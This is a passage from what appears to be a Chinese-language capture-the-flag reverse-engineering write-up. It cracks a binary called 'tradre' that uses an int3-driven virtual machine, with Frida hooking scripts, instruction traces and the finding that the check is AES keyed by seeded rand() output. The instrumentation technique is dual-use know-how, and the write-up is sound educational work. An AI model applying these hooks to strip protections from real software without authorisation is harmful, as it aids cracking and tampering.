 def _instrument(self, pid):
 print(f"✔ attach(pid={pid})")
 session = self._device.attach(pid)
 session.on("detached", lambda reason: self._reactor.schedule(lambda: self._on_detached(pid, session, reason)))
 print("✔ enable_child_gating()")
 session.enable_child_gating()
 print("✔ create_script()")
 with open('hook.js', 'r', encoding='utf-8') as file:
 content = file.read()
 print(content)

 script = session.create_script(
 content
 )
 script.on("message", lambda message, data: self._reactor.schedule(lambda: self._on_message(pid, message)))
 print("✔ load()")
 script.load()
 print(f"✔ resume(pid={pid})")
 self._device.resume(pid)
 self._sessions.add(session)

 def _on_child_added(self, child):
 print(f"⚡ child_added: {child}")
 self._instrument(child.pid)
 fd_dir = f"/proc/{child.pid}/fd"

 # 列出文件描述符（stdin: 0, stdout: 1, stderr: 2）
 fds = os.listdir(fd_dir)
 print("File descriptors:", fds)

 # 向子进程的标准输入写入数据
 with open(f"{fd_dir}/0", 'w', encoding='utf-8') as fd_stdin:
 fd_stdin.write("flagggggggggggggggg\n")
 fd_stdin.flush()

 def _on_child_removed(self, child):
 print(f"⚡ child_removed: {child}")

 def _on_output(self, pid, fd, data):
 print(f"⚡ output: pid={pid}, fd={fd}, data={repr(data)}")

 def _on_detached(self, pid, session, reason):
 print(f"⚡ detached: pid={pid}, reason='{reason}'")
 self._sessions.remove(session)
 self._reactor.schedule(self._stop_if_idle, delay=0.5)

 def _on_message(self, pid, message):
 print(f"⚡ message: pid={pid}, payload={message['payload']}")

app = Application()
app.run()
```

401BC4到401F81是所有的handler，中间都是判断寄存器某些标志的，控制跳转

is开头系列是一些标志判断跳转，如果返回1，则直接跳转到目标rip，为0则下一个node，最后统一设置设置rip，如果是2345 handler，则是调用Call系列的函数

通过一个RIP映射表去找到触发int3的RIP对应的RIP数据，然后通过handler返回值执行不同虚拟机代码

Case 0 条件判断假 : 跳转到next_idx

Case 1 条件判断真 : 跳转到alt_idx

Case 2: Ret Pop

Case 3: Call RIP

Case 4: Save stack 保存next_idx

Case 5: 映射RIP，重定位

分块提取代码：

block按地址分块提取，写个正则匹配伪代码

```
import re

with open('a.asm', 'r', encoding='utf-8') as file:
 input_string = file.read()
print(input_string)

pattern = r"loc_40([0-9a-fA-F]+);"

addresses = re.findall(pattern, input_string)
list = []
for addresse in addresses:
 list.append(int(addresse,16))
list2 = sorted(list)

# 打印结果
for li in list2:
 print( hex(li+0x400000)+",",end="")
0x400afd,0x400b03,0x400b6e,0x400b79,0x400b7c,0x400b81,0x400bab,0x400bbe,0x400bf8,0x400bfe,0x400c10,0x400c25,0x400c34,0x400c47,0x400c4f,0x400c74,0x400c7c,0x400c84,0x400c8c,0x400c96,0x400ccf,0x400cdf,0x400d1f,0x400d45,0x400d4d,0x400d58,0x400d5b,0x400d90,0x400da3,0x400ddb,0x400de0,0x400def,0x400e1a,0x400e22,0x400e3a,0x400e55,0x400e5d,0x400f5c,0x400f6a,0x400f7a,0x400f83,0x400fb1,0x400fc1,0x400fc9,0x400fdb,0x400fee,0x400ff6,0x400ffb,0x400ffc,0x401010,0x401018,0x401034,0x40104d,0x401060,0x401073,0x401080,0x40117f,0x401184,0x40119e,0x4011b1,0x4011c4,0x4011ff,0x40120a,0x40120b,0x40120c,0x401213,0x40122e,0x401249,0x401254,0x40125c,0x40129f,0x4012aa,0x4012b2,0x4012b8,0x4012c0,0x4012c1,0x4012c3,0x4012e7,0x4012ef,0x40130a,0x401312,0x401319,0x401324,0x40132a,0x40133d,0x40137f,0x40138a,0x40138b,0x401390,0x4013c3,0x4013ce,0x4013e0,0x4013f4,0x401407,0x40140f,0x40141c,0x40142f,0x401441,0x401476,0x40148b,0x401490,0x401498,0x4014a0,0x4014a1,0x4014bd,0x4014c4,0x4014c7,0x4014cd,0x4014d5,0x4014da,0x4014dc,0x4014f1,0x4014fa,0x401505,0x40151a,0x401525,0x401538,0x401561,0x401566,0x401576,0x401589,0x40158a,0x40158b,0x401594,0x40159c,0x4015a1,0x4015ad,0x4015b2,0x4015ba,0x4015cc,0x4015e3,0x401612,0x401633,0x40163e,0x401658,0x40165e,0x401672,0x401684,0x4016bf,0x401702,0x401703,0x40170a,0x401713,0x40171b,0x401726,0x4017b9,0x4017c4,0x4017d1,0x4017e1,0x4017f4,0x401802,0x40180d,0x401831,0x401839,0x401843,0x40184e,0x40185b,0x401864,0x4018a3,0x4018b7,0x4018bc,0x4018cc,0x4018ce,0x4018e2,0x4018e5,0x4018f0,0x40193c,0x401953,0x40195e,0x4019a2,
```

Hook.js Trace asm

```
'use strict';

const TARGET_MODULE_NAME = 'tradre';

var block = [0x400afd, 0x400b03, 0x400b6e, 0x400b79, 0x400b7c, 0x400b81, 0x400bab, 0x400bbe, 0x400bf8, 0x400bfe, 0x400c10, 0x400c25, 0x400c34, 0x400c47, 0x400c4f, 0x400c74, 0x400c7c, 0x400c84, 0x400c8c, 0x400c96, 0x400ccf, 0x400cdf, 0x400d1f, 0x400d45, 0x400d4d, 0x400d58, 0x400d5b, 0x400d90, 0x400da3, 0x400ddb, 0x400de0, 0x400def, 0x400e1a, 0x400e22, 0x400e3a, 0x400e55, 0x400e5d, 0x400f5c, 0x400f6a, 0x400f7a, 0x400f83, 0x400fb1, 0x400fc1, 0x400fc9, 0x400fdb, 0x400fee, 0x400ff6, 0x400ffb, 0x400ffc, 0x401010, 0x401018, 0x401034, 0x40104d, 0x401060, 0x401073, 0x401080, 0x40117f, 0x401184, 0x40119e, 0x4011b1, 0x4011c4, 0x4011ff, 0x40120a, 0x40120b, 0x40120c, 0x401213, 0x40122e, 0x401249, 0x401254, 0x40125c, 0x40129f, 0x4012aa, 0x4012b2, 0x4012b8, 0x4012c0, 0x4012c1, 0x4012c3, 0x4012e7, 0x4012ef, 0x40130a, 0x401312, 0x401319, 0x401324, 0x40132a, 0x40133d, 0x40137f, 0x40138a, 0x40138b, 0x401390, 0x4013c3, 0x4013ce, 0x4013e0, 0x4013f4, 0x401407, 0x40140f, 0x40141c, 0x40142f, 0x401441, 0x401476, 0x40148b, 0x401490, 0x401498, 0x4014a0, 0x4014a1, 0x4014bd, 0x4014c4, 0x4014c7, 0x4014cd, 0x4014d5, 0x4014da, 0x4014dc, 0x4014f1, 0x4014fa, 0x401505, 0x40151a, 0x401525, 0x401538, 0x401561, 0x401566, 0x401576, 0x401589, 0x40158a, 0x40158b, 0x401594, 0x40159c, 0x4015a1, 0x4015ad, 0x4015b2, 0x4015ba, 0x4015cc, 0x4015e3, 0x401612, 0x401633, 0x40163e, 0x401658, 0x40165e, 0x401672, 0x401684, 0x4016bf, 0x401702, 0x401703, 0x40170a, 0x401713, 0x40171b, 0x401726, 0x4017b9, 0x4017c4, 0x4017d1, 0x4017e1, 0x4017f4, 0x401802, 0x40180d, 0x401831, 0x401839, 0x401843, 0x40184e, 0x40185b, 0x401864, 0x4018a3, 0x4018b7, 0x4018bc, 0x4018cc, 0x4018ce, 0x4018e2, 0x4018e5, 0x4018f0, 0x40193c, 0x401953, 0x40195e, 0x4019a2]
var file_path = "trace.log.asm";
console.log(file_path);
var file_handle = new File(file_path, "w+");

function log(str) {

 file_handle.write(str);
 file_handle.flush();
}

const libc = (function() {
 const openPtr = Module.findExportByName(null, 'open');
 const readPtr = Module.findExportByName(null, 'read');
 const closePtr = Module.findExportByName(null, 'close');
 if (!openPtr || !readPtr || !closePtr) {
 // 仍然允许脚本在没有这些符号的环境中尽早失败
 // 但我们 don't throw here — caller will see nulls and can fallback to Process.getModuleByName
 return { open: null, read: null, close: null };
 }
 return {
 open: new NativeFunction(openPtr, 'int', ['pointer', 'int', 'int']),
 read: new NativeFunction(readPtr, 'int', ['int', 'pointer', 'int']),
 close: new NativeFunction(closePtr, 'int', ['int'])
 };
})();

function readProcMaps() {
 if (!libc.open || !libc.read || !libc.close) {
 throw new Error('libc open/read/close not available via Module.findExportByName');
 }

 const pathPtr = Memory.allocUtf8String('/proc/self/maps');
 const O_RDONLY = 0;
 const fd = libc.open(pathPtr, O_RDONLY, 0);
 if (fd < 0) {
 throw new Error('open(/proc/self/maps) failed, fd=' + fd);
 }

 try {
 // 动态读取：循环直到 read 返回 0 或小于 buffer 大小
 const CHUNK = 32 * 1024; // 32KB per read
 let parts = [];
 let totalRead = 0;
 while (true) {
 const buf = Memory.alloc(CHUNK);
 const n = libc.read(fd, buf, CHUNK);
 if (n < 0) {
 throw new Error('read failed, n=' + n);
 }
 if (n === 0) {
 break; // EOF
 }
 // 将本次读到的 bytes 转为 JS string（不要求 null 结尾，因为我们指定长度）
 const s = Memory.readUtf8String(buf, n);
 parts.push(s);
 totalRead += n;
 // 如果本次读小于 CHUNK，说明 EOF 了
 if (n < CHUNK) break;
 // else loop to read more
 }
 const full = parts.join('');
 // 解析每行（忽略空行）
 const lines = full.split('\n').filter(l => l.length > 0);
 const parsed = lines.map(line => {
 const parts = line.trim().split(/\s+/);
 const range = parts[0];
 const perms = parts[1] || '';
 const offset = parts[2] || '';
 const dev = parts[3] || '';
 const inode = parts[4] || '';
 const pathname = parts.length > 5 ? parts.slice(5).join(' ') : null;
 const [startStr, endStr] = range.split('-');
 return {
 start: ptr('0x' + startStr),
 end: ptr('0x' + endStr),
 perms: perms,
 offset: offset,
 dev: dev,
 inode: inode,
 pathname: pathname,
 raw: line
 };
 });
 return parsed;
 } finally {
 // 确保关闭 fd（即便上面抛错）
 try { libc.close(fd); } catch (e) { /* ignore close errors */ }
 }
}

// 在 /proc/self/maps 中查找模块基址：按 pathname 包含匹配，返回第一个匹配行的 start
function findBaseFromProcMaps(modNameOrPathFragment) {
 const maps = readProcMaps(); // 每次调用都会 fresh 读取
 for (let i = 0; i < maps.length; i++) {
 const m = maps[i];
 if (m.pathname && m.pathname.indexOf(modNameOrPathFragment) !== -1) {
 return m.start;
 }
 }
 return null;
}

// 把静态绝对地址 (例如 0x401BC4, 基于 IMAGE_PREFERRED_BASE) 转为 runtime address（使用 /proc/self/maps 的 base）
function staticToRuntimeAddrUsingProc(staticAddr, moduleNameFragment) {
 const base = findBaseFromProcMaps(moduleNameFragment);
 if (!base) {
 throw new Error('module base not found in /proc/self/maps for ' + moduleNameFragment);
 }
 const IMAGE_PREFERRED_BASE = 0x400000;
 const offset = staticAddr - IMAGE_PREFERRED_BASE;
 return base.add(offset);
}

// 示例如何读取 runtimeAddr 的 8 字节并打印 hex（用 readByteArray -> BigInt）
function read8HexFromAddr(addr) {
 const range = Process.findRangeByAddress(addr);
 if (!range) {
 throw new Error('address not mapped: ' + addr.toString());
 }
 // 如果页不可读，可以尝试 Memory.protect，但调用者决定是否尝试
 const arr = Memory.readByteArray(addr, 8);
 if (arr === null) return null;
 const u8 = new Uint8Array(arr);
 let big = 0n;
 for (let i = 0; i < u8.length; i++) {
 big |= BigInt(u8[i]) << BigInt(8 * i);
 }
 return big;
}

function attachAndHook() {

 const mod = Process.getModuleByName(TARGET_MODULE_NAME);

 const addr1 = mod.base.add(0x21B2);

 const addr2 = mod.base.add(0x203D);

 const addr3 = mod.base.add(0x2103);

 const addr4 = mod.base.add(0x211F); // true

 const addr5 = mod.base.add(0x213E); // false

 const addr6 = mod.base.add(0x2372); // none

 const addr7 = mod.base.add(0x238D); // set rip

 const base = findBaseFromProcMaps("tradre");
 //const addr4 = mod.base.add(0x21B2);

 Interceptor.attach(addr1, {
 onEnter: function (args) {
 const rax = this.context.rax;

 const t = this.context.rbp.sub(0x200);
 const t2 = this.context.rbp.sub(0x200 + 16);
 const _rip = Memory.readU64(t) - 1;
 const _rdi = Memory.readU64(t2);
 const hex = '0x' + (_rip >>> 0).toString(16);
 const hex2 = '0x' + (_rdi >>> 0).toString(16);

 if(rax == 0x400870)
 {
 // srand seed
 console.log(`Seed: ${hex2}`);
 }

 const pltEntries = [
 [0x400810, '_puts'],
 [0x400820, '__stack_chk_fail'],
 [0x400830, '_printf'],
 [0x400840, '_memset'],
 [0x400850, '_alarm'],
 [0x400860, '_read'],
 [0x400870, '_srand'],
 [0x400880, '_signal'],
 [0x400890, '_ptrace'],
 [0x4008A0, '_setvbuf'],
 [0x4008B0, '_perror'],
 [0x4008C0, '_atoi'],
 [0x4008D0, '_exit'],
 [0x4008E0, '_wait'],
 [0x4008F0, '_fork'],
 [0x400900, '_rand']
 ];

 const IMAGE_PREFERRED_BASE = 0x400000;

 const compareList = pltEntries.map(([absKey, name, num]) => {
 const absPtr = ptr('0x' + absKey.toString(16));
 let relPtr = null;
 if (absKey >= IMAGE_PREFERRED_BASE) {
 const offset = absKey - IMAGE_PREFERRED_BASE;
 try {
 relPtr = mod.base.add(offset);
 } catch (e) {
 relPtr = null;
 }
 }
 return { absPtr, relPtr, name, num, absHex: '0x' + absKey.toString(16) };
 });

 let matched = null;
 for (let i = 0; i < compareList.length; i++) {
 const item = compareList[i];
 try {
 if (item.absPtr && rax.equals(item.absPtr)) {
 matched = item;
 break;
 }
 if (item.relPtr && rax.equals(item.relPtr)) {
 matched = item;
 break;
 }
 } catch (e) {
 }
 }
 log(`${(_rip >>> 0).toString(16)}:call ${matched.name}\n`)
 console.log(`rip ${hex} call ${matched.name}(${rax.toString()})`);
 // const cursor_ = Memory.readU64(base.add(0x606AA0-0x400000));
 // const new_cursor_ = Memory.readU64(base.add(cursor_-0x400000));
 // const ret_address = Memory.readU64(base.add(new_cursor_.add(24)-0x400000));
 // console.log(`rip ${hex} call ${matched.name}(${rax.toString()})`);
 // console.log(`ret ${'0x' + (ret_address >>> 0).toString(16)}`);
 },
 onLeave: function (retval) {
 }
 });

 Interceptor.attach(addr2, {
 onEnter: function (args) {
 const _rip = this.context.rdx - 1;
 console.log(`rip -> ${'0x' + (_rip >>> 0).toString(16)}`);

 var blockIdx = block.indexOf(_rip + 1)
 if (blockIdx != -1) {
 var end = _rip - 1
 var start = block[blockIdx - 1]
 var ins = Instruction.parse(ptr(start))
 log(ins.address.toString(16) + ":" + ins.toString() + "\n")
 while (ins.address < end) {
 var p = ins.next
 ins = Instruction.parse(p)
 log(ins.address.toString(16) + ":" + ins.toString() + "\n")
 }
 }

 },
 onLeave: function (retval) {
 }
 });

 Interceptor.attach(addr3, {
 onEnter: function (args) {
 const rax = this.context.rax;
 const rdi = this.context.rdi;
 const handlerEntries = [
 [0x401BC4, "jc", "jnc"],
 [0x401C31, "jl", "jge"],
 [0x401CA6, "jle", "jg"],
 [0x401D22, "jne", "je"],
 [0x401D5B, "je", "jne"],
 [0x401D94, "js", "jns"],
 [0x401DCD, "jns", "js"],
 [0x401E06, "ja", "jbe"],
 [0x401E4E, "jbe", "ja"],
 [0x401E96, "ret_2", ""],
 [0x401EA5, "ret_3", ""],
 [0x401EB4, "ret_4", ""],
 [0x401EC3, "ret_5", ""],
 [0x401F0C, "jg", "jle"],
 [0x401F81, "je", "jne"]
 ];

 const _prip = rdi.add(16*8);
 const _rip = Memory.readU64(_prip) - 1;
 const _rip_str = '0x' + (_rip >>> 0).toString(16);

 const IMAGE_PREFERRED_BASE = 0x400000;

 const compareList = handlerEntries.map(([absKey, name, rename]) => {
 const absPtr = ptr('0x' + absKey.toString(16));
 let relPtr = null;
 if (absKey >= IMAGE_PREFERRED_BASE) {
 const offset = absKey - IMAGE_PREFERRED_BASE;
 try {
 relPtr = mod.base.add(offset);
 } catch (e) {
 relPtr = null;
 }
 }
 return { absPtr, relPtr, name, rename, absHex: '0x' + absKey.toString(16) };
 });

 let matched = null;
 for (let i = 0; i < compareList.length; i++) {
 const item = compareList[i];
 try {
 if (item.absPtr && rax.equals(item.absPtr)) {
 matched = item;
 break;
 }
 if (item.relPtr && rax.equals(item.relPtr)) {
 matched = item;
 break;
 }
 } catch (e) {
 }
 }

 if (matched) {
 if(matched.name!="ret_2"&&matched.name!="ret_3"&&matched.name!="ret_4"&&matched.name!="ret_5")
 {
 const cursor = Memory.readU64(base.add(0x606AA0-0x400000));

 const true_cursor = Memory.readU64(base.add(cursor+8-0x400000));

 const false_cursor = Memory.readU64(base.add(cursor-0x400000));

 const true_rip = Memory.readU64(base.add(true_cursor+24-0x400000));

 const false_rip = Memory.readU64(base.add(false_cursor+24-0x400000));

 console.log(`rip ${_rip_str} on call handler`);
 console.log(`-${matched.name} ${'0x' + (true_rip >>> 0).toString(16)}`);
 console.log(`-${matched.rename} ${'0x' + (false_rip >>> 0).toString(16)}`);
 }
 else
 {
 console.log(`${matched.name}`);
 }
 } else {
 //console.log(`Handler not found in HandlerMap`);
 }
 },
 onLeave: function (retval) {
 }
 });

 Interceptor.attach(addr4, {
 onEnter: function (args) {
 const _cursor = this.context.rax;
 // const b8 = Memory.readU64(base.add(0x606AA0-0x400000));
 // const rip = Memory.readU64(base.add(b8+24-0x400000));

 // console.log(`${b9.toString()}`);
 // const b9 = read8HexFromAddr(f2);

 // console.log(`${b9.toString()}`);
 //const _rip = Memory.readU64(_cursor + 24);
 console.log(`true`);
 },
 onLeave: function (retval) {
 }
 });

 Interceptor.attach(addr5, {
 onEnter: function (args) {
 const _cursor = this.context.rax;
 //const _rip = Memory.readU64(_cursor + 24);
 console.log(`false`);
 },
 onLeave: function (retval) {
 }
 });

 Interceptor.attach(addr6, {
 onEnter: function (args) {
 const _cursor = this.context.rax;

 const jmp_to = Memory.readU64(base.add(_cursor.add(24)-0x400000));

 console.log(`none`);
 console.log(`-jmp ${'0x' + (jmp_to >>> 0).toString(16)}`);
 },
 onLeave: function (retval) {
 }
 });

 // Interceptor.attach(addr7, {
 // onEnter: function (args) {
 // const _cursor = this.context.rax;
 // //const _rip = Memory.readU64(_cursor + 24);
 // console.log(`to: ${'0x' + (_cursor >>> 0).toString(16)}`);
 // },
 // onLeave: function (retval) {
 // }
 // });
 // --- addr4 plac
}

setTimeout(attachAndHook, 0);
```

部分Trace结果如下：

```
4018ce:push rbp
4018cf:mov rbp, rsp
4018d2:sub rsp, 0x20
4018d6:mov qword ptr [rbp - 0x18], rdi
4018da:lea rdi, [rip + 0x3057]
4018e1:int3
4018e1:call _puts
401254:lea rdi, [rip + 0x3725]
40125b:int3
40125b:call _puts
4012aa:lea rdi, [rip + 0x3717]
4012b1:int3
4012b1:call _puts
4012e7:lea rdi, [rip + 0x3722]
4012ee:int3
4012ee:call _puts
400e55:lea rdi, [rip + 0x3bfc]
400e5c:int3
400e5c:call _puts
400d45:lea rdi, [rip + 0x3d54]
400d4c:int3
400d4c:call _puts
400fc1:lea rdi, [rip + 0x3b20]
400fc8:int3
400fc8:call _puts
400bf8:mov edi, 0x10000
400bfd:int3
400bfd:call _srand
400fee:mov dword ptr [rbp - 8], 0
400ff5:int3
400b7c:cmp dword ptr [rbp - 8], 7
400b80:int3
4012b8:mov dword ptr [rbp - 4], 0
4012bf:int3
4014d5:cmp dword ptr [rbp - 4], 0x1f
4014d9:int3
401726:mov eax, dword ptr [rbp - 8]
401729:shl eax, 5
40172c:mov edx, eax
40172e:mov eax, dword ptr [rbp - 4]
401731:add eax, edx
401733:movsxd rdx, eax
401736:lea rax, [rip + 0x2048e3]
40173d:movzx esi, byte ptr [rdx + rax]
401741:mov eax, dword ptr [rbp - 4]
401744:movsxd rdx, eax
401747:mov rax, qword ptr [rbp - 0x18]
40174b:add rax, rdx
40174e:movzx ecx, byte ptr [rax]
401751:mov eax, dword ptr [rbp - 8]
401754:shl eax, 5
401757:mov edx, eax
401759:mov eax, dword ptr [rbp - 4]
40175c:add eax, edx
40175e:xor ecx, esi
401760:movsxd rdx, eax
401763:lea rax, [rip + 0x2048b6]
40176a:mov byte ptr [rdx + rax], cl
40176d:mov eax, dword ptr [rbp - 8]
401770:shl eax, 5
401773:mov edx, eax
401775:mov eax, dword ptr [rbp - 4]
401778:add eax, edx
40177a:movsxd rdx, eax
40177d:lea rax, [rip + 0x20499c]
401784:movzx esi, byte ptr [rdx + rax]
401788:mov eax, dword ptr [rbp - 4]
40178b:movsxd rdx, eax
40178e:mov rax, qword ptr [rbp - 0x18]
401792:add rax, rdx
401795:movzx ecx, byte ptr [rax]
401798:mov eax, dword ptr [rbp - 8]
40179b:shl eax, 5
40179e:mov edx, eax
4017a0:mov eax, dword ptr [rbp - 4]
4017a3:add eax, edx
```

以下为Trace分析：

Xor (函数开头32字节和密文异或）

```
400dfa:movzx edx, byte ptr [rbp + rax - 0x140]
400e02:mov eax, dword ptr [rbp - 0x1e0]
400e08:add eax, 0x10
400e0b:cdqe
400e0d:movzx eax, byte ptr [rbp + rax - 0x160]
400e15:xor eax, edx
400e17:mov ebx, eax
400e19:int3

40171b:mov rax, qword ptr [rbp - 0x1b8]
400c4f:mov eax, dword ptr [rbp - 0x1e0]
400c55:cdqe
400c57:movzx edx, byte ptr [rbp + rax - 0x140]
400c5f:mov eax, dword ptr [rbp - 0x1e0]
400c65:cdqe
400c67:movzx eax, byte ptr [rbp + rax - 0x160]
400c6f:xor eax, edx
400c71:mov ebx, eax
400c73:int3
0xe2 ^ 0xf2
0x8b ^ 0x61
0x55 ^ 0x8c
0x38 ^ 0x91
0x69 ^ 0x93
0xfa ^ 0xea
0x80 ^ 0xf5
0xc2 ^ 0xad
0x64 ^ 0xde
0x4e ^ 0xec
0x7f ^ 0xec
0xe7 ^ 0xa7
0x13 ^ 0x77
0x6 ^ 0x6e
0x14 ^ 0x7e
0xc5 ^ 0x38
0xc0 ^ 0x53
0x13 ^ 0x7b
0xd3 ^ 0x8a
0x12 ^ 0x69
0x6b ^ 0x66
0xbd ^ 0x32
0xf2 ^ 0x66
0xc7 ^ 0x2d
0x88 ^ 0xed
0x44 ^ 0xf3
0x3e ^ 0x8e
0x9 ^ 0x86
0xe8 ^ 0xa3
0xa3 ^ 0x6a
0x83 ^ 0x21
0x30 ^ 0xd2
```

Rand

```
401589:call _rand
401034:mov edx, eax
401036:mov eax, dword ptr [rbp - 0x1e0]
40103c:cdqe
40103e:mov byte ptr [rbp + rax - 0x180], dl
401045:add dword ptr [rbp - 0x1e0], 1
40104c:int3
400c7c:cmp dword ptr [rbp - 0x1e0], 0xf
```

Rand2（将上一个rand值作为下一个srand seed）

```
401702:call _rand
400b79:mov edi, eax
400b7b:int3
400b7b:call _srand
4014dc:mov dword ptr [rbp - 0x1dc], 0
4014e6:mov dword ptr [rbp - 0x1e0], 0
4014f0:int3
401713:cmp dword ptr [rbp - 0x1e0], 0xf
40171a:int3
400c4f:mov eax, dword ptr [rbp - 0x1e0]
400c55:cdqe
400c57:movzx edx, byte ptr [rbp + rax - 0x140]
400c5f:mov eax, dword ptr [rbp - 0x1e0]
400c65:cdqe
400c67:movzx eax, byte ptr [rbp + rax - 0x160]
400c6f:xor eax, edx
400c71:mov ebx, eax
400c73:int3
400c73:call _rand
400b81:xor eax, ebx
400b83:mov byte ptr [rbp - 0x1e2], al
400b89:movzx edx, byte ptr [rbp - 0x1e2]
400b90:mov rcx, qword ptr [rip + 0x205eb1]
400b97:mov eax, dword ptr [rbp - 0x1e0]
400b9d:cdqe
400b9f:add rax, rcx
400ba2:movzx eax, byte ptr [rax]
400ba5:movsx eax, al
400ba8:cmp edx, eax
400baa:int3
401831:add dword ptr [rbp - 0x1e0], 1
401838:int3
401713:cmp dword ptr [rbp - 0x1e0], 0xf
40171a:int3
400c4f:mov eax, dword ptr [rbp - 0x1e0]
400c55:cdqe
400c57:movzx edx, byte ptr [rbp + rax - 0x140]
400c5f:mov eax, dword ptr [rbp - 0x1e0]
400c65:cdqe
400c67:movzx eax, byte ptr [rbp + rax - 0x160]
400c6f:xor eax, edx
400c71:mov ebx, eax
400c73:int3
srand(0x10000)
20FAF0F4 683E3770 288F7EBB B6927C0 3F401131 38D02DCA 6C11C0EE 192D805E 3DD56C58 590C93B2 48FAC172 268EE4EA 17580D02 425B46F3 7DC91BFF 12BC7BE6 5011E654 
F4 70 BB C0 31 CA EE 5E 58 B2 72 EA 02 F3 FF E6
srand(5011E654)
F8 44 C6 BA B1 E5 0E 3B A2 4B B5 AA 4A 89 C7 A0 19 BD EC 5E DE C1 C3 87 75 E6 12 71 61 EA F4 59
```

密文比较

```
0x43 == 0xe8
0x6f == 0xae
0x6e == 0x1f
0x67 == 0x13
0x72 == 0x4b
0x61 == 0xf5
0x74 == 0x7b
0x75 == 0x54
0x6c == 0x18
0x61 == 0xe9
0x74 == 0x26
0x69 == 0xea
0x6f == 0x2e
0x6e == 0xe1
0x73 == 0xad
0x21 == 0x5d
0xe2 ^ 0x47
0x4b15e2f8 ^ 0xa5
0x8b ^ 0x10
0x1565544 ^ 0x9b
0x55 ^ 0xab
0x2f740fc6 ^ 0xfe
0x38 ^ 0x2c
0x64a58cba ^ 0x14
0x69 ^ 0x2
0x6d6befb1 ^ 0x6b
0xfa ^ 0x7
0x1bb60fe5 ^ 0xfd
0x80 ^ 0x35
0x5ac2680e ^ 0xb5
0xc2 ^ 0x15
0x11536f3b ^ 0xd7
0x64 ^ 0x7e
0x6a406da2 ^ 0x1a
0x4e ^ 0x8c
0x1252584b ^ 0xc2
0x7f ^ 0x30
0x354322b5 ^ 0x4f
0xe7 ^ 0x5c
0x326d6caa ^ 0xbb
0x13 ^ 0x69
0x7ad0b64a ^ 0x7a
0x6 ^ 0xf7
0xac53389 ^ 0xf1
0x14 ^ 0x19
0x41a3dfc7 ^ 0xd
0xc5 ^ 0x73
0x49f698a0 ^ 0xb6
```

hook2.js

```
'use strict';

const TARGET_MODULE_NAME = 'tradre';

function attachAndHook() {

 const mod = Process.getModuleByName(TARGET_MODULE_NAME);

 Interceptor.attach(mod.base.add(0x0C6F), {
 onEnter: function (args) {
 const rax = this.context.rax;
 const rdx = this.context.rdx;

 console.log(`${rax.toString()} ^ ${rdx.toString()}`);
 // console.log(`${rdx.toString()}`);
 },
 onLeave: function (retval) {
 }
 });
 Interceptor.attach(mod.base.add(0xe15), {
 onEnter: function (args) {
 const rax = this.context.rax;
 const rdx = this.context.rdx;

 console.log(`${rax.toString()} ^ ${rdx.toString()}`);
 // console.log(`${rdx.toString()}`);
 },
 onLeave: function (retval) {
 }
 });
 Interceptor.attach(mod.base.add(0xb81), {
 onEnter: function (args) {
 const rax = this.context.rax;
 const rbx = this.context.rbx;

 console.log(`${rax.toString()} ^ ${rbx.toString()}`);
 // console.log(`${rdx.toString()}`);
 },
 onLeave: function (retval) {
 }
 });

 Interceptor.attach(mod.base.add(0xe15), {
 onEnter: function (args) {
 const rax = this.context.rax;
 const rdx = this.context.rdx;

 console.log(`${rax.toString()} ^ ${rdx.toString()}`);
 // console.log(`${rdx.toString()}`);
 },
 onLeave: function (retval) {
 }
 });

 Interceptor.attach(mod.base.add(0xBA8), {
 onEnter: function (args) {
 const rax = this.context.rax;
 const rdx = this.context.rdx;

 console.log(`${rax.toString()} == ${rdx.toString()}`);
 },
 onLeave: function (retval) {
 }
 });

 Interceptor.attach(mod.base.add(0xBE5), {
 onEnter: function (args) {
 const rax = this.context.rax;
 const rdx = this.context.rdx;

 console.log(`${rax.toString()} == ${rdx.toString()}`);
 },
 onLeave: function (retval) {
 }
 });

 // --- addr4 plac
}

setTimeout(attachAndHook, 0);
```

Output

```
0xe2 ^ 0x47
0x4b15e2f8 ^ 0xa5
0x43 == 0x5d
0x8b ^ 0x10
0x1565544 ^ 0x9b
0x6f == 0xdf
0x55 ^ 0xab
0x2f740fc6 ^ 0xfe
0x6e == 0x38
0x38 ^ 0x2c
0x64a58cba ^ 0x14
0x67 == 0xae
0x69 ^ 0x2
0x6d6befb1 ^ 0x6b
0x72 == 0xda
0xfa ^ 0x7
0x1bb60fe5 ^ 0xfd
0x61 == 0x18
0x80 ^ 0x35
0x5ac2680e ^ 0xb5
0x74 == 0xbb
0xc2 ^ 0x15
0x11536f3b ^ 0xd7
0x75 == 0xec
0x64 ^ 0x7e
0x6a406da2 ^ 0x1a
0x6c == 0xb8
0x4e ^ 0x8c
0x1252584b ^ 0xc2
0x61 == 0x89
0x7f ^ 0x30
0x354322b5 ^ 0x4f
0x74 == 0xfa
0xe7 ^ 0x5c
0x326d6caa ^ 0xbb
0x69 == 0x11
0x13 ^ 0x69
0x7ad0b64a ^ 0x7a
0x6f == 0x30
0x6 ^ 0xf7
0xac53389 ^ 0xf1
0x6e == 0x78
0x14 ^ 0x19
0x41a3dfc7 ^ 0xd
0x73 == 0xca
0xc5 ^ 0x73
0x49f698a0 ^ 0xb6
0x21 == 0x16
0xc0 ^ 0xab
0xc0 ^ 0xab
0x54 == 0x72
0x13 ^ 0x7c
0x13 ^ 0x7c
0x68 == 0xd2
0xd3 ^ 0x64
0xd3 ^ 0x64
0x69 == 0x5b
0x12 ^ 0x6
0x12 ^ 0x6
0x73 == 0x4a
0x6b ^ 0x86
0x6b ^ 0x86
0x20 == 0x33
0xbd ^ 0xfa
0xbd ^ 0xfa
0x69 == 0x86
0xf2 ^ 0x68
0xf2 ^ 0x68
0x73 == 0x59
0xc7 ^ 0x6f
0xc7 ^ 0x6f
0x20 == 0x2f
0x88 ^ 0xbd
0x88 ^ 0xbd
0x74 == 0x40
0x44 ^ 0xfb
0x44 ^ 0xfb
0x68 == 0x59
0x3e ^ 0x86
0x3e ^ 0x86
0x65 == 0xaa
0x9 ^ 0xc6
0x9 ^ 0xc6
0x20 == 0xbe
0xe8 ^ 0xb
0xe8 ^ 0xb
⚡ output: pid=54475, fd=1, data=b'This is a fake flag!\n'0x63 == 0x82

0xa3 ^ 0x98
0xa3 ^ 0x98
0x6f == 0xd1
0x83 ^ 0xba
0x83 ^ 0xba
0x72 == 0xcd
0x30 ^ 0xac
0x30 ^ 0xac
0x72 == 0xc5
```

开头两个sbox解密还原代码，两个sbox是标准的AES盒，中间也有看到轮加密类似代码，猜测是标准AES，hook得到XOR前的密文，经过验证证明是标准AES，密钥为前16次rand值。

```
#include <iostream>
#include <windows.h>

int main()
{
